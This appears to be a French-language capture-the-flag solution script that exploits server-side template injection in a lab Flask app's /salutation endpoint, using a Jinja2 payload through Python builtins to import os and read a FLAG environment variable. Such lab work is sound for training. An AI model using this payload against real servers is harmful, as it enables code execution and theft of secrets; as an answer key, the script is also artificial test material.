"""Solution web-06 : injection Jinja2 pour exécuter du code côté serveur."""
import os

from app import app

client = app.test_client()
os.environ.setdefault("FLAG", "FLAG{ssti_jinja2_execution_de_code}")

normal = client.get("/salutation?nom=Alice")
print("Requête normale :", normal.get_data(as_text=True).strip())

# {{7*7}} est le test classique pour détecter une SSTI
probe = client.get("/salutation?nom={{7*7}}")
print("Détection SSTI  :", probe.get_data(as_text=True).strip())

# Exploitation : lire une variable d'environnement du serveur via les
# objets internes de Python accessibles depuis Jinja2.
payload = (
    "{{ self.__init__.__globals__.__builtins__.__import__('os')"
    ".environ.get('FLAG') }}"
)
r = client.get("/salutation", query_string={"nom": payload})
print("Flag exfiltré   :", r.get_data(as_text=True).strip())
